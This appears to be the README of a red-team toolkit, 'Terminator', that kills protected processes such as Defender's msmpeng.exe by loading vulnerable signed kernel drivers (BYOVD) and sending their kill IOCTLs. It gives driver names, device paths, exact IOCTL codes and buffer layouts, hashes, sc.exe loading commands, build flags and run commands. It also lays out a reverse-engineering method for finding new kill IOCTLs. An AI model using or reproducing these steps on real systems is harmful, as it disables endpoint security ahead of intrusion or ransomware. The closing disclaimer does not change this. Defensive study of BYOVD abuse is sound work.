# Terminator — Red Team Process Killer

A collection of kernel-mode process termination tools leveraging vulnerable
signed drivers (BYOVD) to kill protected processes from user mode.

Every binary in [`bin/`](bin/) is **verified on real hardware** (12.12.2026):
a live victim process was spawned, hit by the killer's IOCTL through its own
driver, and confirmed dead. Nothing unverified ships here.

## ✅ Verified Working (10/10 PASS)

| Killer | Driver | Device | Result |
|--------|--------|--------|--------|
| `terminator_kvcore.exe` | `kvcore.sys` (Jiangmin AV, CVE-2026-19193) | `\KvCorePortX0` (filter port) | PASS |
| `terminator_Alinubx.exe` | `Alinubx.sys` (Cruciferra) | `\\.\Alinubx` | PASS |
| `terminator_DCRCVDrv.exe` | `DCRCVDrv.sys` (Cruciferra/MocoMsys) | `\\.\DCRCVDRV_U` | PASS |
| `terminator_eb.exe` | `eb.sys` (rootkit) | `\\.\eb` | PASS |
| `terminator_GoFly64.exe` | `GoFly64.sys` (Nanjing Siyanrui) | `\\.\GoFly` | PASS |
| `terminator_PoisonX.exe` | `PoisonX.sys` (MS HCP, 0day vs CrowdStrike) | `\\.\{F8284233-48F4-4680-ADDD-F8284233}` | PASS |
| `terminator_wsftprm.exe` | `wsftprm.sys` (Warsaw/Topaz, CVE-2023-52271) | `\\.\Warsaw_PM` | PASS |
| `terminator_NSecKrnl.exe` | `NSecKrnl.sys` (ValleyRAT, CVE-2025-68947) | `\\.\NSecKrnl` | PASS ×2 |
| `terminator_ZYArKit.exe` | `ZYArKit.sys` (V-secure 2.0) | `\\.\ZyArk` | PASS ×2 |
| `terminator_Truesight.exe` | `truesight.sys` (Adlice/Check Point RogueKiller) | `\\.\TrueSight` | PASS ×2 |

Quick start (admin):

```bat
cd "D:\Offensive  tool'kit\RED TEAM TOOLS\Malware\Terminator\bin"
start victim.exe
sc.exe create kvcore type= kernel start= demand binPath= "..\driver\kvcore.sys"
sc.exe start kvcore
terminator_kvcore.exe -proc victim.exe
sc.exe stop kvcore & sc.exe delete kvcore
```

## Project Structure

```
Terminator/
├── src/                     # C++ sources – one killer per driver
│   ├── terminator.hpp       # shared class interface
│   └── terminator_<Variant>.cpp
├── driver/                  # the vulnerable drivers (.sys) used by bin/
└── bin/                     # verified killers (table above) + victim.exe
```

Only the verified set is committed; the rest of the 51-variant research pool
(sources and samples) is kept out of the repo on purpose.

## Compilation

Requires MinGW-w64 (GCC) on Windows. Output: standalone static executables.

```
g++ src\terminator_<Variant>.cpp -o bin\terminator_<Variant>.exe ^
    -Oz -ffunction-sections -fdata-sections ^
    -static -static-libgcc -static-libstdc++ -Wl,--gc-sections -W
```

Flags breakdown:

| Flag | Purpose |
|------|---------|
| `-Oz` | Optimize for minimum size |
| `-ffunction-sections` / `-fdata-sections` | Place each function/data in a separate section |
| `-static` / `-static-libgcc` / `-static-libstdc++` | Static linking (no runtime DLL dependencies) |
| `-Wl,--gc-sections` | Linker garbage-collects unused sections |
| `-W` | Enable warnings |

## Technical Focus

All killers share one architecture:

- Enumerate running processes via `CreateToolhelp32Snapshot()`
- Case-insensitively match target process names
- Continuously monitor for targets (300 ms interval)
- Send the driver's kernel-mode kill IOCTL (`DeviceIoControl`) or
  minifilter message (`FilterSendMessage`)

Common output:

```
[+] Connected to driver. Monitoring for processes...
[*] Sending IOCTL 0x22E044 to terminate PID 17548...
[+] Success! IOCTL sent for PID 17548.
```

### Verified variants

| Variant | Driver | Device | IOCTL | Input | Notes |
|---------|--------|--------|-------|-------|-------|
| kvcore | `kvcore.sys` | `\KvCorePortX0` (filter port) | `FilterSendMessage` | 104 bytes, cmd 0x1D, PID @0x18 | Jiangmin AV, CVE-2026-19193 |
| Alinubx | `Alinubx.sys` | `\\.\Alinubx` | `0x222024` | 8 bytes (DWORD PID + DWORD exit status) | Cruciferra BYOVD (CnCrypt) |
| DCRCVDrv | `DCRCVDrv.sys` | `\\.\DCRCVDRV_U` | `0x2205C0` | 4 bytes (DWORD PID) | Cruciferra (MocoMsys); input length check `>= 4` |
| eb | `eb.sys` | `\\.\eb` | `0x222024` | 4 bytes (DWORD PID) | eb.sys rootkit (research by @j3h4ck) |
| GoFly64 | `GoFly64.sys` | `\\.\GoFly` | `0x12227A` | 4 bytes (DWORD PID) | WFP network filter, also abused in the wild |
| PoisonX | `PoisonX.sys` | `\\.\{F8284233-48F4-4680-ADDD-F8284233}` | `0x22E010` | ASCII decimal PID string | Microsoft HCP signed (2025), 0day used against CrowdStrike Falcon |
| wsftprm | `wsftprm.sys` | `\\.\Warsaw_PM` | `0x22201C` | 1036 bytes (PID as DWORD in first 4 bytes) | Warsaw / Topaz OFD, CVE-2023-52271, not on MS blocklist |
| NSecKrnl | `NSecKrnl.sys` | `\\.\NSecKrnl` | `0x2248E0` | 8 bytes (QWORD PID) | CVE-2025-68947 (ValleyRAT); **driver always returns `STATUS_UNSUCCESSFUL`** — Error 31 in the log is normal, the kill happens |
| ZYArKit | `ZYArKit.sys` | `\\.\ZyArk` | `0x22CEF0` | 2108 bytes (process handle @2096, exit code @2100) | V-secure 2.0 (KOSEC); OpenProcess first |
| Truesight | `truesight.sys` | `\\.\TrueSight` | `0x22E044` | 4 bytes (DWORD PID) | Adlice/Check Point RogueKiller; see the RE case study below |

### Driver Hashes (SHA256 + MD5)

| Driver | SHA256 | MD5 | Size |
|--------|--------|-----|------|
| `kvcore.sys` | `ae4abb650c7df1d3654afc814617de6f6589dc2c3be434154b3be0f6521e2259` | `109cdc24ccd4872a3e4bf6f2d4f3c3d4` | 180 KB |
| `Alinubx.sys` | `611b3ba687b7f46319a19609605ddfe5225e6d85277d8e923eea3fdb6f7b5b61` | `10b3049f4a954665512eca5d24728c89` | 526 KB |
| `DCRCVDrv.sys` | `87e8d39db624f37d3e77aedf487a2dfd197f71a4730ea74f4e7a4341deaec2ff` | `567c158ee0858f8e941d4ab7a6c18dbc` | 138 KB |
| `eb.sys` | `97bd65e98cdc4e93d49edd4ea905d43a61244df0fd3323e6649330de3b1be091` | `4e5136230ec590ce6ef038aac6e72cb2` | 49 KB |
| `GoFly64.sys` | `2fdfdd13a0c548bb68c9d5aa8599a9265d4659da3e237fe7a42ac6ac06b9a06a` | `26b2da88cb95b98b46bb985f67f76154` | 129 KB |
| `PoisonX.sys` | `a5035cbd6c31616288aa66d98e5a25441ee38651fb5f330676319f921bb816a4` | `2cc835399634d1f8f50e465201bfd877` | 19 KB |
| `wsftprm.sys` | `ff5dbdcf6d7ae5d97b6f3ef412df0b977ba4a844c45b30ca78c0eeb2653d69a8` | `2f4b5a0d98bc4e5616f2dd04337ae674` | 38 KB |
| `NSecKrnl.sys` | `206f27ae820783b7755bca89f83a0fe096dbb510018dd65b63fc80bd20c03261` | `80961850786d6531f075b8a6f9a756ad` | 24 KB |
| `ZYArKit.sys` | `46883bc25c77678f60c1b836f4c438d87158c9af6b229f533522f635a0d5276e` | `d751a1ebc49ecd3ce75ef683878057db` | 91 KB |
| `truesight.sys` | `bfc2ef3b404294fe2fa05a8b71c7f786b58519175b7202a69fe30f45e607ff1c` | `f53fa44c7b591a2be105344790543369` | 52 KB |

## Usage Guide

### Prerequisites

Load the matching driver (Administrator required). General pattern:

```cmd
sc.exe create <ServiceName> type=kernel binPath="C:\Path\To\Terminator\driver\<Driver>.sys"
sc.exe start <ServiceName>
```

The `<ServiceName>` does not matter for most drivers (the device/symlink is
fixed in the driver code); `binPath` must point at the matching `.sys` from
`driver/`. Minifilter variants (kvcore) are the same: the service name can be
anything, the comm port is fixed.

Cleanup after the test: `sc.exe stop <svc> & sc.exe delete <svc>`.

### Run a killer

All variants use the same syntax:

```cmd
bin\terminator_<Variant>.exe -proc <process_name1> [process_name2] ...
```

```cmd
bin\terminator_DCRCVDrv.exe -proc msmpeng.exe
bin\terminator_PoisonX.exe -proc MSASCui.exe
bin\terminator_Truesight.exe -proc notepad.exe victim.exe
```

## Finding the Kill IOCTL (RE methodology)

A candidate control code `c` for a driver `D` is vulnerable iff all three
predicates hold:

```
vulnerable(c) = openable(DACL) ∧ dispatched(c) ∧ reachesSink(c)
```

- **openable(DACL)** — the device can be opened from user mode. Empirical
  gate: `CreateFileW` against `\\.<name>` (the kernel performs the ACE check
  for us). Statically visible only when the SD string is hardcoded (rare for AV).
- **dispatched(c)** — `c` belongs to the driver's dispatch namespace: either
  a normalized `sub reg, 0xBASE` chain (then `c = BASE + small offset`, which
  survives even when the full constant is not present as a single immediate)
  or a full-code `mov/cmp reg, 0xCODE` branch.
- **reachesSink(c)** — the handler of `c` (window after the branch, plus one
  level of local helper functions) reaches a kill sink:
  `ZwTerminateProcess` / `NtTerminateProcess` / `PsLookupProcessByProcessId` /
  APC injection — imported directly or runtime-resolved
  (string → `MmGetSystemRoutineAddress` → global → `call [global]`).

Worked example (Truesight, 12.12.2026): the kill IOCTL `0x22E044` was **not**
in either `sub-base` chain (`0x22dc00`, `0x22e048`), but in a third
full-code branch: `mov eax,0x22e044; je 0x1400018bc` → `0x140001690`
(DWORD PID from buffer) → `0x140002b7c` = open → `ZwTerminateProcess(h,0)`
→ close, all three primitives runtime-resolved. All three predicates
verified → PASS ×2.

## Testing

The verification recipe behind every "PASS" in the table (elevated):

1. `sc.exe create/start` the driver from `driver/`
2. confirm the device opens: 3× `CreateFileW(\\.<name>)` succeed
3. spawn `bin\victim.exe` (infinite sleep, no windows, no shims)
4. run the killer from `bin/` with `-proc victim.exe`
5. victim dead within the monitoring window → **PASS**, then
   `sc.exe stop/delete`

## Disclaimer

> **This tool is for authorized security research and red team exercises only.**
>
> Unauthorized use against systems you do not own or have explicit permission
> to test is illegal. The author assumes no liability for misuse. Ensure you
> have written authorization before deploying in any environment.
>
> The vulnerable drivers are intentionally flawed for demonstration purposes
> and should **never** be deployed in production.
